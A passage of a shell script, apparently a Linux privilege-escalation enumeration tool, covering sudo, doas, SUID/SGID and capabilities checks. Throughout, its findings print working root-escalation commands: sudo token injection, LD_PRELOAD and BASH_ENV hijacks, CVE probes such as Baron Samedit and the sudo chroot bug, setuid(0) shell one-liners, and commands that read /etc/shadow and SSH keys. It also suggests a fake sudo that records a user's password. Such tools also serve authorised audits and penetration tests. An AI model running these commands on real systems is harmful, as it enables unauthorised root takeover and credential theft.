    n=$(ps -u "$me" -o sid=,comm= 2>/dev/null | awk -v s="$os" '$1 != s && $2 ~ /^-?(bash|sh|zsh|dash|ksh)$/' | wc -l)
    [ "$n" -gt 0 ] && mid "ptrace_scope 0 and $n other shells of $me run: when one used sudo in the last 15 minutes, sudo_inject takes over its time stamp ($(have gdb && echo 'gdb is here' || echo 'upload gdb'))"
  fi
  # time stamp files: a writable one is a sudo without the password (write_sudo_token)
  for d in /run/sudo/ts /var/run/sudo/ts /var/lib/sudo/ts /var/db/sudo/ts /var/lib/sudo /var/db/sudo; do
    [ -d "$d" ] && [ "$myuid" != 0 ] || continue
    [ -w "$d" ] && hi 'Writable sudo time stamp' "you can write the sudo time stamp folder $d: write_sudo_token \$\$ > $d/$me, then sudo asks no password"
    for t in "$d"/*; do [ -f "$t" ] && [ -w "$t" ] && hi 'Writable sudo time stamp' "you can write the sudo time stamp $t: write_sudo_token \$\$ > $t"; done
  done
  DEF=$(printf '%s\n' "$SL" | awk '/Matching Defaults/ {f = 1; next} /may run the following/ {f = 0} f')
  if [ -n "$DEF" ]; then
    case $DEF in *'!env_reset'*) hi 'sudo !env_reset' "sudo Defaults !env_reset: your environment reaches the command (PATH without secure_path, HOME, NODE_OPTIONS, PAGER; sudo still drops LD_*, BASH_ENV, PYTHONPATH, PERL5LIB)";; esac
    for v in LD_PRELOAD LD_LIBRARY_PATH; do case $DEF in *env_keep*$v*) hi 'sudo LD_PRELOAD' "sudo keeps $v: preload your own library (gcc -shared -fPIC with _init calling setuid(0) and /bin/sh)";; esac; done
    case $DEF in *env_keep*BASH_ENV*|*env_keep*[\ ,\"+=]ENV[\ ,\"]*|*env_keep*[\ ,\"+=]ENV) hi 'sudo BASH_ENV' "sudo keeps BASH_ENV: BASH_ENV=/dev/shm/x.sh sudo <a rule that is a bash script or starts bash>, x.sh runs as root first";; esac
    for v in XDG_CONFIG_HOME GIT_ PAGER EDITOR VISUAL http_proxy https_proxy DOTNET_STARTUP_HOOKS VIMINIT LESSOPEN GIT_CONFIG PS4 SSLKEYLOGFILE TF_VAR TF_CLI_CONFIG_FILE; do
      case $DEF in *env_keep*$v*) mid "sudo keeps $v: a kept variable steers the allowed command";; esac
    done
    case $DEF in *env_keep*HOME*|*'!always_set_home'*) mid "sudo keeps HOME: the command reads its settings from your home (terraform .terraformrc, git, vim, pip, npm)";; esac
    case $DEF in *env_keep*[\ ,\"+=]PATH*) hi 'sudo keeps PATH' "sudo keeps PATH: a bare command inside the allowed script runs yours first";; esac
    case $DEF in *requiretty*) case $DEF in *'!requiretty'*) ;; *) inf "sudo wants a terminal (requiretty): python3 -c 'import pty; pty.spawn(\"/bin/bash\")' first";; esac;; esac
    SP=$(printf '%s\n' "$DEF" | tr ',' '\n' | sed -n 's/^[[:space:]]*secure_path=//p' | head -1 | sed 's/\\:/:/g' | tr -d '"')
    if [ -z "$SP" ]; then mid "sudo has no secure_path: your PATH is used for bare commands"
    else
      for d in $(printf '%s' "$SP" | tr ':' ' '); do
        [ "$myuid" != 0 ] || break
        if [ -d "$d" ]; then [ -w "$d" ] && hi 'Writable secure_path folder' "sudo secure_path holds $d, which you can write: a bare command in an allowed script runs your file of that name"
        else dd=${d%/*}; [ -d "${dd:-/}" ] && [ -w "${dd:-/}" ] && hi 'Writable secure_path folder' "sudo secure_path holds $d, which does not exist, and you can write ${dd:-/}: create it and plant commands"; fi
      done
    fi
    case $DEF in *pwfeedback*) vlt "$SV" 1.8.31 && hi 'sudo CVE-2019-18634' "sudo pwfeedback with sudo $SV: CVE-2019-18634 buffer overflow";; esac
  fi
  printf '%s\n' "$SL" | awk '/may run the following/ {f = 1; next} f' | sed 's/^ *//' | grep '^(' > "$W/rules"
  while read -r line; do
    runas=${line%%)*}; runas=${runas#\(}; ru=${runas%%:*}
    rest=${line#*) }; cmds=$(printf '%s' "$rest" | sed 's/^\([A-Z_]*: *\)*//'); tags=${rest%"$cmds"}
    case " $ru " in *'!root'*) lab='any user but root';; *root*|*ALL*) lab=root;; *) lab="user $ru, a lateral step";; esac
    case $tags in *NOPASSWD*) np='no password';; *) np='asks your password';; esac
    case $ru in *'!root'*) vlt "$SV" 1.8.28 && hi 'sudo CVE-2019-14287' "sudo rule ($runas) with sudo $SV: CVE-2019-14287, sudo -u#-1 <command> runs as root";; esac
    printf '%s\n' "$cmds" | awk '{gsub(/, \//, "\n/"); gsub(/, ALL/, "\nALL"); gsub(/, sudoedit/, "\nsudoedit"); gsub(/, !/, "\n!"); print}' > "$W/cmds"
    while read -r cmd; do
      bin=${cmd%% *}; b=${bin##*/}; args=; case $cmd in *' '*) args=${cmd#* };; esac
      case $bin in
        '!'*) inf "sudo denies $cmd (a deny list next to ALL is bypassable: copy the binary, use another shell)"; continue;;
        ALL) hi 'Full sudo' "sudo ALL as $lab ($np): sudo su -"; continue;;
        sudoedit) mid "sudoedit $args as $lab ($np): symlink or wildcard in the path writes a root file"
          vin "$SV" 1.8.0 1.9.12p2 && hi 'sudoedit CVE-2023-22809' "sudoedit with sudo $SV: CVE-2023-22809, EDITOR='vim -- /etc/sudoers' sudoedit $args"; continue;;
        /*) ;;
        *) hi 'sudo command without a path' "sudo rule names a command without a path: $cmd  -> put your own $bin first in PATH";;
      esac
      printf '%s\n' "$bin" >> "$W/sbins"
      g=$(grade sudo "$bin"); st=$(stype "$bin")
      case $g in
        S|W|R) hi 'sudo GTFOBins' "sudo $cmd as $lab ($np): GTFOBins sudo $(gname "$bin"), $(gword "$g")";;
        X) mid "sudo $cmd as $lab ($np): GTFOBins sudo $(gname "$bin"), $(gword "$g")";;
        *) mid "sudo $cmd as $lab ($np): not on GTFOBins, read what it does";;
      esac
      case $b in
        apport-cli) hi 'sudo apport-cli' "sudo apport-cli: pager escape CVE-2023-1326 (apport-cli -f, choose V, then !/bin/bash)";;
        below) hi 'below CVE-2025-27591' "sudo below: /var/log/below symlink to /etc/passwd, CVE-2025-27591";;
        cryptsetup) hi 'sudo cryptsetup' "sudo cryptsetup: open a LUKS image you built with a SUID bash inside, then mount it";;
        insmod|modprobe) hi 'sudo modprobe' "sudo $b: load your own kernel module, or modprobe -C with an install line";;
        useradd|usermod|adduser|gpasswd|visudo|chpasswd|vipw) hi 'sudo account tools' "sudo $b: add yourself to sudo or set the root password";;
        initctl|ifup|ifdown|iptables|ip6tables|reboot|shutdown|poweroff) mid "sudo $b: needs a writable job, config or boot script to pay off";;
        needrestart) hi 'sudo needrestart' "sudo needrestart: -c loads a Perl config you write";;
        luvit|luajit|lua5*) hi 'sudo luvit' "sudo $b: os.execute('/bin/sh') runs as the target account";;
        dstat) mid "sudo dstat: a plugin dstat_x.py in ~/.dstat or /usr/local/share/dstat runs as root (dstat --x)";;
        snap) mid "sudo snap: install a local snap whose install hook runs as root (--dangerous --devmode)";;
        dnf|yum|rpm|dpkg|apt|apt-get|pkg|apk|pacman) mid "sudo $b: a package you build runs its install script as root";;
        prusaslicer|prusa-slicer|PrusaSlicer) hi 'sudo PrusaSlicer' "sudo $b as $lab: a .3mf project you write carries a post-processing script that runs on G-code export (PrusaSlicer up to 2.6.1)";;
        terraform) tdir=$(printf '%s' "$args" | sed -n 's/.*-chdir=\([^ ]*\).*/\1/p')
          if { [ -n "$tdir" ] && [ -w "$tdir" ]; } || case $DEF in *env_keep*HOME*|*'!env_reset'*) true;; *) false;; esac; then
            hi 'sudo terraform' "sudo terraform as $lab: a provider dev_overrides in ~/.terraformrc (kept HOME) or a local-exec in a folder you write runs your program; TF_VAR_ with a link reads or writes root files"
          else mid "sudo terraform as $lab: check which of HOME, TF_CLI_CONFIG_FILE, TF_VAR_ the rule keeps, and whether you write its -chdir folder"; fi;;
        procmon) mid "sudo procmon: traces other accounts' processes and their arguments (passwords on command lines)";;
        runc|ctr|nerdctl|crictl|podman) hi 'sudo container runtime' "sudo $b as $lab: a container with the host / bind mounted (ctr run --mount type=bind,src=/,dst=/host,options=rbind; runc spec with a / bind)";;
        ldconfig) hi 'sudo ldconfig' "sudo ldconfig as $lab: sudo ldconfig /dev/shm (or -f FILE; glibc 2.44 also --install CACHE, -t TUNCONF) makes root programs load your library";;
        ssh-keygen) inf "sudo ssh-keygen: -s CA_KEY signs a user certificate with a key only root reads (see TrustedUserCAKeys), -D loads a library";;
        tcpdump) inf "sudo tcpdump: -z ./x.sh -G1 -w /dev/null runs x.sh as root; a second -w and -Z root beat options fixed in the rule";;
        zip) inf "sudo zip: zip x.zip f -T -TT 'sh #' runs a command";;
      esac
      case $args in *'*'*)
        if [ "$g" = R ] || [ "$g" = W ] || inlist "$(gname "$bin")" "less more vim nano cat head tail cp mv tee chmod chown tac nl base64 xxd strings dd"; then
          ex=$(printf '%s' "$args" | sed 's#\*#../../../../etc/shadow#'); hi 'sudo wildcard traversal' "sudo $cmd as $lab: the * also takes ../ and more files: sudo $bin $ex"
        else mid "wildcard in the sudo rule: $cmd  -> ../ traversal or extra options ride in the * (GTFOArgs)"; fi;;
      esac
      chk "$bin" "sudo rule" </dev/null
      # a script of the rule: show what it does (imports, bare commands, files it reads)
      [ -z "$g" ] && [ -f "$bin" ] && [ -r "$bin" ] && ! owned "$bin" && istext "$bin" && { inf "$bin:"; grep -vE '^[[:space:]]*(#|$)' "$bin" 2>/dev/null | cut -c1-160 | rows 8; }
      case $tags in *SETENV*)
        case $st in
          python) hi 'sudo SETENV' "sudo SETENV on the python script $bin: sudo PYTHONPATH=/dev/shm $cmd with /dev/shm/<module>.py (it imports: $(pyimports "$bin"))";;
          bash) hi 'sudo SETENV' "sudo SETENV on the bash script $bin: sudo BASH_ENV=/dev/shm/x.sh $cmd (x.sh runs as root first)";;
          perl) hi 'sudo SETENV' "sudo SETENV on the perl program $bin: sudo PERL5LIB=/dev/shm PERL5OPT=-Mx $cmd with /dev/shm/x.pm";;
          ruby) hi 'sudo SETENV' "sudo SETENV on the ruby program $bin: sudo RUBYLIB=/dev/shm RUBYOPT=-rx $cmd with /dev/shm/x.rb";;
          node) hi 'sudo SETENV' "sudo SETENV on the node program $bin: sudo NODE_OPTIONS='--require /dev/shm/x.js' $cmd";;
          *) hi 'sudo SETENV' "sudo SETENV on $cmd: sudo LD_PRELOAD=/dev/shm/x.so $cmd (a library whose constructor runs setuid(0) and a shell)";;
        esac;;
      esac
      set -f; for a in $args; do case $a in /*'*'*) ;; /*) chk "$a" "sudo rule argument" </dev/null;; esac; done; set +f
    done < "$W/cmds"
  done < "$W/rules"
  # variables kept for an interpreter, and a rule that runs a program of that language
  if [ -n "$DEF" ]; then
    for v in PYTHONPATH:python PERL5LIB:perl PERL5OPT:perl RUBYLIB:ruby RUBYOPT:ruby NODE_OPTIONS:node NODE_PATH:node; do
      case $DEF in *env_keep*${v%%:*}*) ;; *) continue;; esac
      hit=; while read -r sb; do [ "$(stype "$sb")" = "${v#*:}" ] && hit="$hit $sb"; done < "$W/sbins"
      if [ -n "$hit" ]; then hi 'sudo env_keep' "sudo keeps ${v%%:*} and a rule runs a ${v#*:} program ($hit): ${v%%:*}=/dev/shm/... sudo$hit"
      else mid "sudo keeps ${v%%:*}: it steers any ${v#*:} program a rule starts"; fi
    done
  fi
  # a version in a range says nothing about the patch level of the package: the answer of sudo to one harmless call does. Both calls
  # carry -n (no password is asked or tried) and no payload: sudo prints an error or its usage and ends. Without a way to run them
  # with no terminal and under a time limit the test is printed for you to type
  tm=; have timeout && tm='timeout 4'
  if vin "$SV" 1.8.2 1.9.5p2; then
    SE=; if [ "$NOTTY" = 1 ] || [ -n "$tm" ]; then SE=$(NT $tm sudoedit -n -s / 2>&1 </dev/null | head -3); fi
    case "$SE" in
      *usage:*|*'invalid option'*) det "sudo $SV is in the Baron Samedit range but sudoedit -s / answers with its usage: patched";;
      sudoedit:*) hi 'sudo CVE-2021-3156' "sudo $SV takes sudoedit -s / (its answer starts with 'sudoedit:', a patched sudo prints its usage): Baron Samedit CVE-2021-3156";;
      *) ker "sudo $SV is in the Baron Samedit range (CVE-2021-3156), test: sudoedit -s /  ('sudoedit:' in the answer means vulnerable, 'usage:' means patched)";;
    esac
  fi
  # chroot bug: a vulnerable sudo resolves the chroot before it checks the rules and before it asks for a password
  if vin "$SV" 1.9.14 1.9.17p1; then
    SE=; if [ "$NOTTY" = 1 ] || [ -n "$tm" ]; then SE=$(NT $tm sudo -n -R woot woot 2>&1 </dev/null | head -3); fi
    case "$SE" in
      *woot*'No such file'*) hi 'sudo CVE-2025-32463' "sudo $SV answers 'woot: No such file or directory' to sudo -R woot woot: CVE-2025-32463 chroot (nsswitch.conf and a library in woot/)";;
      *'not permitted'*|*usage*|*'invalid option'*|*'not allowed'*) det "sudo $SV is in the CVE-2025-32463 range but refuses -R: patched";;
      *'password is required'*) det "sudo $SV is in the CVE-2025-32463 range, but it asks for the password before it looks at -R (a vulnerable sudo answers 'woot: No such file or directory' first): patched";;
      *) ker "sudo $SV: CVE-2025-32463 chroot range, test: sudo -R woot woot  ('woot: No such file or directory' means vulnerable, a refusal of -R means patched)";;
    esac
  fi
  # host-bound rules: CVE-2025-32462 lets sudo -h <host> use a rule written for another host
  hl=$( { hostname 2>/dev/null; awk '$1 !~ /^#/ {for (i = 2; i <= NF; i++) print $i}' /etc/hosts 2>/dev/null; sed -n 's/^[[:space:]]*Host[[:space:]]\{1,\}//p' "$HOME/.ssh/config" 2>/dev/null | tr ' ' '\n'; awk '{print $1}' "$HOME/.ssh/known_hosts" 2>/dev/null | tr ',' '\n' | grep -v '^|'; } | sed 's/^\[//; s/\].*//' | grep -vE '^(localhost|ip6-|[*]|$)|[*?]' | sort -u | head -10)
  hn=$(hostname 2>/dev/null)
  for h in $hl; do
    [ "$h" = "$hn" ] && continue
    HL=$(T 5 sudo -n -l -h "$h" 2>&1 </dev/null)
    case $HL in *"may run the following"*) ;; *) continue;; esac
    [ "$(printf '%s\n' "$HL" | grep '^ *(')" = "$(printf '%s\n' "$SL" | grep '^ *(')" ] && continue
    if vin "$SV" 1.8.8 1.9.17p1; then hi 'sudo CVE-2025-32462' "sudo -l -h $h shows rules for host $h that this host does not get, and sudo $SV takes -h for commands too (CVE-2025-32462): sudo -h $h <command>"
    else mid "sudo -l -h $h shows rules for host $h (sudo $SV is patched: they apply on that host only)"; fi
    printf '%s\n' "$HL" | grep '^ *(' | ind
  done
  for f in /etc/sudoers /etc/sudoers.d/*; do
    [ -f "$f" ] && [ -r "$f" ] && [ "$myuid" != 0 ] || continue
    mid "you can read $f:"; grep -vE '^[[:space:]]*(#|$)' "$f" 2>/dev/null | ind
    grep -qE '^[^#]*[[:space:]][A-Za-z0-9_.-]+[[:space:]]*=[[:space:]]*\(' "$f" 2>/dev/null && vlt "$SV" 1.9.17p1 && ker "sudo $SV with host-bound rules: CVE-2025-32462, sudo -h <host in the rule> -l"
  done
  # a person who types sudo here: a fake sudo first in PATH catches the password
  if [ "$myuid" != 0 ] && { [ -f "$HOME/.sudo_as_admin_successful" ] || inlist sudo "$mygroups" || inlist wheel "$mygroups" || inlist admin "$mygroups"; }; then
    mid "$me may use sudo with its password: a fake sudo in a folder first in PATH (export PATH in ~/.bashrc) records it the next time the person types it"
  fi
else det "no sudo binary"; fi
for f in /etc/doas.conf /usr/local/etc/doas.conf /usr/pkg/etc/doas.conf; do
  [ -r "$f" ] || continue
  grep -vE '^[[:space:]]*(#|$)' "$f" | while read -r l; do
    case $l in deny*) inf "doas ($f): $l"; continue;; esac
    nt=; case $l in *nopass*) nt=', no password';; esac
    case " $l " in *' keepenv '*|*'setenv {'*) nt="$nt, keeps your environment (LD_PRELOAD, BASH_ENV, PATH reach the command)";; esac
    c=$(printf '%s' "$l" | sed -n 's/.* cmd \([^ ]*\).*/\1/p')
    if [ -z "$c" ]; then hi 'doas rule' "doas rule with no cmd ($f): $l  -> any command$nt: doas sh"
    else
      case $l in *nopass*|*keepenv*) hi 'doas rule' "doas ($f): $l$nt";; *) mid "doas ($f): $l";; esac
      g=$(grade sudo "$c"); [ -n "$g" ] && hi 'doas GTFOBins' "doas command $c: GTFOBins sudo $(gname "$c"), $(gword "$g")"
      case ${c##*/} in dstat) mid "doas dstat: a plugin dstat_x.py in /usr/local/share/dstat or ~/.dstat runs as root (dstat --x)";; esac
      chk "$c" "doas rule" </dev/null
    fi
  done
done
# doas with a config you cannot read: the rule is not known. The test is yours to type: the script starts nothing through doas.
# The line names the GTFOBins programs that are on this host
dr=0; for f in /etc/doas.conf /usr/local/etc/doas.conf /usr/pkg/etc/doas.conf; do [ -r "$f" ] && dr=1; done
if have doas && [ "$myuid" != 0 ] && [ "$dr" = 0 ]; then
  dk=
  for b in rsync find vim vi less more awk gawk perl python3 python python2 ruby php node lua env tar zip git nano man ed sed tee cp dd openssl socat nmap bash sh su apt-get dmesg journalctl systemctl dstat tcpdump docker; do
    command -v "$b" >/dev/null 2>&1 && dk="$dk $b"
  done
  mid "doas is installed and its config is not readable: look for the rule in history, docs and backups, doas -n <program> tells you without a password prompt (the script does not run it; GTFOBins programs here:$dk)"
fi

sec "3. SUID and SGID files"
sx() {   # sx FILE KIND
  f=$1; b=${f##*/}; own=$(ls -ld "$f" 2>/dev/null | awk '{print $3 ":" $4}'); ids=$(ls -ldn "$f" 2>/dev/null | awk '{print $3 ":" $4}')
  # the bit gives you nothing when the file is your own (SUID) or its group is one of yours (SGID)
  if [ "$2" = SUID ]; then [ "${ids%%:*}" = "$myuid" ] && return; else inlist "${ids##*:}" "$mygids" && return; fi
  std=0; case $f in /usr/bin/*|/usr/sbin/*|/bin/*|/sbin/*|/usr/lib/*|/usr/lib64/*|/usr/libexec/*|/lib/*|/lib64/*|/opt/google/chrome/*|/usr/share/code/*|/opt/VBoxGuestAdditions*/*) std=1;; esac
  pown=0; owned "$f" && pown=1
  g=$(grade suid "$f")
  # a default SGID file in its default place (ssh-agent, crontab, wall) is not a GTFOBins route
  [ "$2" = SGID ] && [ "$std" = 1 ] && suidok "$b" && g=
  if [ -n "$g" ]; then
    lv=hi; [ "$g" = X ] && lv=mid; gr=
    if [ "$2" = SGID ]; then gr=" with the rights of group ${own##*:}"; case ${own##*:} in root|shadow|disk|docker|lxd|sudo|wheel|adm|staff|kmem) ;; *) lv=mid;; esac; fi
    if [ "$lv" = hi ]; then hi "$2 GTFOBins" "$2 $f ($own): GTFOBins suid $(gname "$f"), $(gword "$g")$gr"; else mid "$2 $f ($own): GTFOBins suid $(gname "$f"), $(gword "$g")$gr"; fi
  fi
  note=
  case $b in
    pkexec) pk=$(T 4 "$f" --version 2>/dev/null | awk '{print $NF}'); pd=$(date -r "$f" +%Y%m%d 2>/dev/null)
      if [ -n "$pk" ] && vlt "$pk" 0.120 && [ -n "$pd" ] && [ "$pd" -lt 20220125 ]; then hi 'PwnKit CVE-2021-4034' "pkexec $pk, file dated $pd (before the 2022-01-25 fix): PwnKit CVE-2021-4034"
      elif [ -n "$pk" ] && vlt "$pk" 0.120; then ker "pkexec $pk is SUID: PwnKit CVE-2021-4034 unless the package is patched (file dated ${pd:-?})"; fi
      [ -n "$pk" ] && vin "$pk" 0.113 0.119 && ker "polkit $pk: CVE-2021-3560 range (needs accountsservice or gnome-control-center on D-Bus)";;
    screen|screen-4.5.0) case "$(T 4 "$f" --version 2>/dev/null)" in *4.05.00*|*4.5.0*) hi 'SUID screen 4.5.0' "SUID screen 4.5.0: ld.so.preload write, EDB 41154";; esac;;
    exim4|exim) ev=$(T 4 "$f" --version 2>/dev/null | sed -n '1s/.*version \([0-9.]*\).*/\1/p'); [ -n "$ev" ] && vin "$ev" 4.87 4.92 && hi 'exim CVE-2019-10149' "exim $ev: CVE-2019-10149 local root"
      # perl_startup: exim starts Perl while it is still root and keeps your environment (fixed in 4.86.2)
      [ -n "$ev" ] && vlt "$ev" 4.86.2 && grep -qsE '^[[:space:]]*perl_startup' /etc/exim*/exim*.conf* /etc/exim*/conf.d/*/* /var/lib/exim*/config.autogenerated /etc/exim/configure /usr/exim/configure 2>/dev/null && hi 'exim perl_startup' "SUID exim $ev with perl_startup in its config: CVE-2016-1531, PERL5LIB=/tmp PERL5OPT=-Mroot $f -ps loads /tmp/root.pm as root (EDB 39549)";;
    ntfs-3g) nv=$(T 4 "$f" --version 2>&1 | grep -oE '20[0-9][0-9][.][0-9]+[.][0-9]+' | head -1); [ -n "$nv" ] && vlt "$nv" 2017.3.23 && hi 'SUID ntfs-3g' "SUID ntfs-3g $nv: CVE-2017-0358 modprobe (EDB 41356)";;
    snap-confine) sn=$(T 4 snap version 2>/dev/null | awk '$1 == "snapd" {print $2}'); [ -n "$sn" ] && vlt "$sn" 2.37.1 && ker "snapd $sn: dirty_sock CVE-2019-7304";;
    Xorg|Xorg.wrap) xv=$(T 4 Xorg -version 2>&1 | sed -n 's/^X.Org X Server \([0-9.]*\).*/\1/p'); [ -n "$xv" ] && vin "$xv" 1.19.0 1.20.3 && ker "SUID Xorg $xv: CVE-2018-14665 -logfile write";;
    enlightenment_sys|enlightenment_ckpasswd|enlightenment_backlight) note=', CVE-2022-37706 before 0.25.4';;
    maidag) note=', CVE-2019-18862 ld.so.preload write';; ndsudo) note=', CVE-2024-32019 PATH hijack';; pinns) note=', CVE-2022-0811 core_pattern';;
    s-nail-privsep) note=', CVE-2017-5899 before 14.8.16';; firejail) note=', CVE-2022-31214 (0.9.68), --join';; dosbox) note=', mount c / and edit root files';;
    tmux) note=', CVE-2011-1496 on 1.3 and 1.4';;
  esac
  if [ -z "$g" ]; then
    if [ "$PKG" = 1 ] && [ "$pown" = 0 ]; then
      sth=; [ "$2" = SUID ] && [ -n "$STH" ] && sth="  (what it opens and does not find: strace -f -e trace=open,openat,access,execve $f 2>&1 | grep ENOENT)"
      mid "$2 that no package owns: $(ls -ld "$f" 2>/dev/null)$note$sth"; scan "$f" "$2 $b"
    elif [ "$std" = 0 ] || ! suidok "$b"; then
      if [ "$PKG" = 1 ] && [ -z "$note" ]; then printf '%s\n' "$f" >> "$W/sx.$2"
      else mid "unusual $2: $(ls -ld "$f" 2>/dev/null)$note"; scan "$f" "$2 $b"; fi
    fi
  fi
  [ -w "$f" ] && [ "$myuid" != 0 ] && hi 'Writable SUID binary' "$2 $f is writable by you: overwrite it with your own program"
  # the bit gives the rights of a person, not of root: a lateral step
  [ "$2" = SUID ] && [ "${ids%%:*}" != 0 ] && [ "$pown" = 0 ] && mid "SUID $f runs as ${own%%:*}, not root: a step to that account"
  return 0
}
while read -r f; do sx "$f" SUID </dev/null; done < "$W/suid"
grep -vxFf "$W/suid" "$W/sgid" | while read -r f; do sx "$f" SGID </dev/null; done
[ -s "$W/suidln" ] && { mid "SUID files with more than one hard link (the same program under another name: find / -samefile <file>):"; cap 10 < "$W/suidln" | ind; }
for k in SUID SGID; do
  [ -s "$W/sx.$k" ] && { inf "$k files from a package, outside the common set (search the name and version for a CVE):"; rows 8 < "$W/sx.$k"; }
done
det "$(wc -l < "$W/suid") SUID and $(wc -l < "$W/sgid") SGID files seen, the default ones are not listed"

sec "4. Capabilities"
# what one capability on one program gives, with the line to type
caphint() {   # caphint CAPS PATH
  cg=$(gname "$2"); ht=
  case $1 in *cap_setuid*)
    case $cg in
      python) ht="$2 -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'";;
      perl) ht="$2 -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'";;
      php) ht="$2 -r 'posix_setuid(0); system(\"/bin/sh\");'";;
      ruby) ht="$2 -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'";;
      node) ht="$2 -e 'process.setuid(0); require(\"child_process\").spawn(\"/bin/sh\", {stdio: [0, 1, 2]})'";;
      gdb) ht="$2 -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit";;
      vim) ht="$2 -c ':py3 import os; os.setuid(0); os.execl(\"/bin/sh\", \"sh\", \"-c\", \"reset; exec sh\")'";;
      *) ht="setuid(0) inside $cg, then a shell";;
    esac;;
  esac
  [ -n "$ht" ] || case $1 in
    *cap_setgid*) ht="setgid to a strong group inside $cg (shadow: read /etc/shadow; disk: debugfs; docker: the socket)";;
    *cap_dac_read_search*) case $cg in
        tar) ht="read any file: $2 -cf - /etc/shadow | tar -xO";;
        python) ht="read any file: $2 -c 'print(open(\"/etc/shadow\").read())'";;
        *) ht="read any file with $cg: /etc/shadow, /root/.ssh/id_rsa";; esac;;
    *cap_dac_override*) ht="write any file with $cg: a uid 0 line in /etc/passwd, or /etc/sudoers";;
    *cap_chown*) ht="chown /etc/shadow (or /etc/passwd) to yourself with $cg, then edit it";;
    *cap_fowner*) ht="chmod 666 /etc/shadow with $cg, then edit it";;
    *cap_setfcap*) ht="setcap cap_setuid+ep on a copy of python with $cg, then setuid(0)";;
    *cap_sys_admin*) ht="mount with $cg: bind your own passwd file over /etc/passwd (mount --bind), then su";;
    *cap_sys_ptrace*) ht="attach to a root process with $cg (gdb -p <root pid>, call system(\"...\")) or inject shellcode";;
    *cap_sys_module*) ht="load your own kernel module with $cg (insmod, or kmod in python)";;
    *cap_sys_rawio*) ht="read /dev/mem and raw disks with $cg";;
    *cap_kill*) ht="kill -USR1 a root node process: its debugger port opens; or stop a root service and take its port";;
    *cap_bpf*|*cap_perfmon*) ht="bpf or perf programs read kernel and process memory";;
    *cap_mknod*) ht="mknod a block device of the disk (in a container: read it as the same uid outside)";;
    *cap_sys_chroot*) ht="chroot into a folder you fill (your own libc, nsswitch.conf) and a SUID-capable program";;
  esac
  printf '%s' "$ht"
}
# names of the capability bits, from bit 0
CAPN='chown dac_override dac_read_search fowner fsetid kill setgid setuid setpcap linux_immutable net_bind_service net_broadcast net_admin net_raw ipc_lock ipc_owner sys_module sys_rawio sys_chroot sys_ptrace sys_pacct sys_admin sys_boot sys_nice sys_resource sys_time sys_tty_config mknod lease audit_write audit_control setfcap mac_override mac_admin syslog wake_alarm block_suspend audit_read perfmon bpf checkpoint_restore'
capdec() {   # capdec HEX: the names of the bits set, without capsh
  awk -v h="$1" -v names="$CAPN" 'BEGIN { n = split(names, nm, " "); h = tolower(h); L = length(h); o = ""
    for (i = 0; i < L; i++) { d = index("0123456789abcdef", substr(h, L - i, 1)) - 1
      for (k = 0; k < 4; k++) if (int(d / 2 ^ k) % 2 == 1) { b = i * 4 + k; o = o (o == "" ? "" : ",") ((b + 1) in nm ? "cap_" nm[b + 1] : "cap_" b) } }
    print o }'
}
STRONGCAP='cap_setuid|cap_setgid|cap_dac_override|cap_dac_read_search|cap_chown|cap_fowner|cap_sys_admin|cap_sys_ptrace|cap_sys_module|cap_setfcap|cap_sys_rawio|cap_mknod|cap_bpf|cap_sys_chroot|cap_kill|cap_perfmon'
if have getcap; then
  T 300 getcap -r / 2>/dev/null > "$W/caps"
  while read -r line; do
    f=${line%% *}; c=${line#* }; c=${c#= }; b=${f##*/}
    case $c in
      =*) hi 'Capabilities' "all capabilities on $f ($c): it acts as root";;
      *cap_setuid*|*cap_setgid*|*cap_dac_override*|*cap_dac_read_search*|*cap_chown*|*cap_fowner*|*cap_sys_admin*|*cap_sys_ptrace*|*cap_sys_module*|*cap_setfcap*|*cap_sys_rawio*|*cap_mknod*|*cap_bpf*|*cap_sys_chroot*|*cap_kill*|*cap_perfmon*)
        # permitted only (=p, no e): the program raises them itself, a package program of that kind is a default
        if ! printf '%s' "$c" | grep -qE '[=+][a-z]*e'; then
          if owned "$f"; then det "capability $c on $f: permitted only, a package program that raises them itself"
          else mid "capability $c on $f: permitted only (no e), the program must raise them itself: read what it does"; fi
        else hi 'Capabilities' "capability $c on $f: $(caphint "$c" "$f")"; fi;;
      *cap_net_raw*|*cap_net_admin*)
        inlist "$b" "ping ping6 mtr-packet gst-ptp-helper arping clockdiff traceroute6.iputils fping fping6 dumpcap kwin_wayland nmap" || mid "capability $c on $f: sniff traffic for cleartext logins";;
      *cap_net_bind_service*) owned "$f" || mid "capability $c on $f: it may take a port below 1024 (a service you stop or that is not started)";;
      *cap_linux_immutable*) mid "capability $c on $f: it removes the immutable flag (chattr -i) from root files";;
      *cap_setpcap*|*cap_syslog*|*cap_sys_boot*|*cap_sys_time*|*cap_sys_resource*) owned "$f" || mid "capability $c on $f";;
      *) inlist "$b" "gnome-keyring-daemon gst-ptp-helper" || inf "capability $c on $f";;
    esac
    [ -w "$f" ] && [ "$myuid" != 0 ] && hi 'Capabilities' "$f carries capabilities and is writable by you"
  done < "$W/caps"
  det "$(wc -l < "$W/caps") files with capabilities"
else mid "no getcap on this host: file capabilities are not checked (upload a static getcap, or read linPEAS)"; fi
# this shell: effective, and the inheritable and ambient sets that a child keeps
ce=$(awk '/^CapEff/ {print $2}' /proc/self/status 2>/dev/null)
[ "$myuid" != 0 ] && [ -n "$ce" ] && [ "$ce" != 0000000000000000 ] && hi 'Shell capabilities' "this shell holds capabilities (CapEff $ce): $(capdec "$ce")"
for k in CapInh CapAmb; do
  v=$(awk -v k="$k:" '$1 == k {print $2}' /proc/self/status 2>/dev/null)
  [ "$myuid" != 0 ] && [ -n "$v" ] && [ "$v" != 0000000000000000 ] && hi 'Shell capabilities' "this shell has $k $v ($(capdec "$v")): a program you start keeps them"
done
cb=$(awk '/^CapBnd/ {print $2}' /proc/self/status 2>/dev/null); det "bounding set $cb"
# capabilities given to users at login (pam_cap)
if [ -r /etc/security/capability.conf ]; then
  pc=$(grep -lE '^[^#]*pam_cap' /etc/pam.d/* 2>/dev/null | tr '\n' ' ')
  grep -vE '^[[:space:]]*(#|$)' /etc/security/capability.conf | while read -r cl; do
    set -f; set -- $cl; set +f; cu=$2; [ -n "$cu" ] || continue
    if [ "$cu" = "$me" ] || [ "$cu" = '*' ] || inlist "${cu#@}" "$mygroups"; then
